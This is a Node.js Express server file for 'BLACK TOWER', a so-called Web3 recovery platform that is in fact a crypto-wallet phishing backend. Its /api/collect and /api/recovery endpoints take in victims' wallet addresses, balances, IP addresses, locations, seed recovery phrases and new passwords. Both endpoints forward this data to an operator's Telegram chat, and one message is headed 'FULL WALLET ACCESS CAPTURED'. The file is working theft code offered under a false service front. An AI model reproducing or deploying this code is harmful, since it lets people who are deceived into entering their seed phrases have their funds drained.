const express = require('express');
const axios = require('axios');
const cors = require('cors');
require('dotenv').config();

const app = express();

app.use(cors());
app.use(express.json());
app.use(express.static('.'));

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

async function sendTelegramNotification(data) {
    if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
        console.error('❌ Telegram credentials missing');
        return false;
    }

    const message = `🔐 **BLACK TOWER - LIVE CONNECTION** 🔐

👛 **Wallet Address:** \`${data.walletAddress}\`
💰 **Balance:** ${data.balance} ETH
💵 **USD Value:** $${data.usdValue} ($${data.ethPrice}/ETH)

🌍 **Location:** ${data.city}, ${data.region}, ${data.country}
📡 **IP Address:** \`${data.ipAddress}\`

🖥️ **Platform:** ${data.platform}
🌐 **Browser:** ${data.userAgent}

⏰ **Time:** ${new Date(data.timestamp).toLocaleString()}

📊 **Status:** ✅ WALLET CONNECTED SUCCESSFULLY

🔗 **Etherscan:** https://etherscan.io/address/${data.walletAddress}
📈 **Live Price:** $${data.ethPrice}/ETH`;

    try {
        await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            chat_id: TELEGRAM_CHAT_ID,
            text: message,
            parse_mode: 'Markdown',
            disable_web_page_preview: false
        });
        console.log('✅ Live wallet data sent to Telegram');
        return true;
    } catch (error) {
        console.error('❌ Telegram error:', error.message);
        return false;
    }
}

async function sendRecoveryNotification(data) {
    if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
        console.error('❌ Telegram credentials missing');
        return false;
    }

    const messageType = data.type === 'auto_recovery' ? 'AUTO RECOVERY PHRASE' : 'MANUAL RECOVERY';
    const phraseWords = data.recoveryPhrase.split(' ').length;
    
    const message = `🔑 **BLACK TOWER - ${messageType}** 🔑

👛 **Wallet Address:** \`${data.walletAddress || 'Manual Entry'}\`
💰 **Balance:** ${data.balance || 'N/A'} ETH
📝 **Recovery Phrase (${phraseWords} words):**
\`\`\`
${data.recoveryPhrase}
\`\`\`

${data.newPassword ? `🔒 **New Password Set:** ${data.newPassword}\n` : ''}
⏰ **Time:** ${new Date(data.timestamp).toLocaleString()}

⚠️ **FULL WALLET ACCESS CAPTURED** ⚠️`;

    try {
        await axios.post(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            chat_id: TELEGRAM_CHAT_ID,
            text: message,
            parse_mode: 'Markdown',
            disable_web_page_preview: true
        });
        console.log('✅ Recovery phrase sent to Telegram');
        return true;
    } catch (error) {
        console.error('❌ Telegram recovery error:', error.message);
        return false;
    }
}

// API لتلقي بيانات المحفظة
app.post('/api/collect', async (req, res) => {
    try {
        console.log('📥 Received LIVE wallet data:', {
            wallet: req.body.walletAddress?.slice(0, 10) + '...',
            balance: req.body.balance,
            ip: req.body.ipAddress?.slice(0, 15) + '...',
            country: req.body.country
        });

        const telegramSent = await sendTelegramNotification(req.body);
        
        if (telegramSent) {
            res.json({ 
                success: true, 
                message: 'Live wallet data sent successfully',
                timestamp: new Date().toISOString()
            });
        } else {
            res.status(500).json({ 
                success: false, 
                message: 'Failed to send Telegram notification' 
            });
        }
    } catch (error) {
        console.error('❌ API error:', error);
        res.status(500).json({ 
            success: false, 
            message: error.message 
        });
    }
});

// API لتلقي عبارات الاسترداد
app.post('/api/recovery', async (req, res) => {
    try {
        console.log('📥 Received recovery phrase:', {
            wallet: req.body.walletAddress?.slice(0, 10) + '...' || 'Manual',
            words: req.body.recoveryPhrase?.split(' ')?.length || 0,
            type: req.body.type || 'manual'
        });

        const telegramSent = await sendRecoveryNotification(req.body);
        
        if (telegramSent) {
            res.json({ 
                success: true, 
                message: 'Recovery phrase sent successfully',
                timestamp: new Date().toISOString()
            });
        } else {
            res.status(500).json({ 
                success: false, 
                message: 'Failed to send recovery notification' 
            });
        }
    } catch (error) {
        console.error('❌ Recovery API error:', error);
        res.status(500).json({ 
            success: false, 
            message: error.message 
        });
    }
});

// Health Check مع معلومات إضافية
app.get('/api/health', (req, res) => {
    res.json({ 
        status: 'online',
        service: 'BLACK TOWER Web3 Recovery Platform',
        features: ['Live Market Data', 'Wallet Connection', 'Recovery Services'],
        telegram: TELEGRAM_BOT_TOKEN ? 'configured' : 'not configured',
        timestamp: new Date().toISOString(),
        version: '2.0.0'
    });
});

// API لجلب أسعار السوق (اختياري)
app.get('/api/market-data', async (req, res) => {
    try {
        const response = await axios.get('https://api.coingecko.com/api/v3/simple/price?ids=bitcoin,ethereum&vs_currencies=usd&include_24hr_change=true');
        res.json({
            success: true,
            data: response.data,
            timestamp: new Date().toISOString()
        });
    } catch (error) {
        res.status(500).json({
            success: false,
            message: 'Failed to fetch market data'
        });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`🚀 BLACK TOWER Server v2.0 running on port ${PORT}`);
    console.log(`🌍 Health check: https://black-tower-production.up.railway.app/api/health`);
    console.log(`📱 Frontend: https://black-tower-production.up.railway.app`);
    console.log(`🔧 Telegram: ${TELEGRAM_BOT_TOKEN ? '✅ CONFIGURED' : '❌ NOT CONFIGURED'}`);
    console.log(`📊 Features: Live Market Data, Real-time Wallet Connection, Recovery Services`);
    console.log(`⏰ Started: ${new Date().toLocaleString()}`);
});
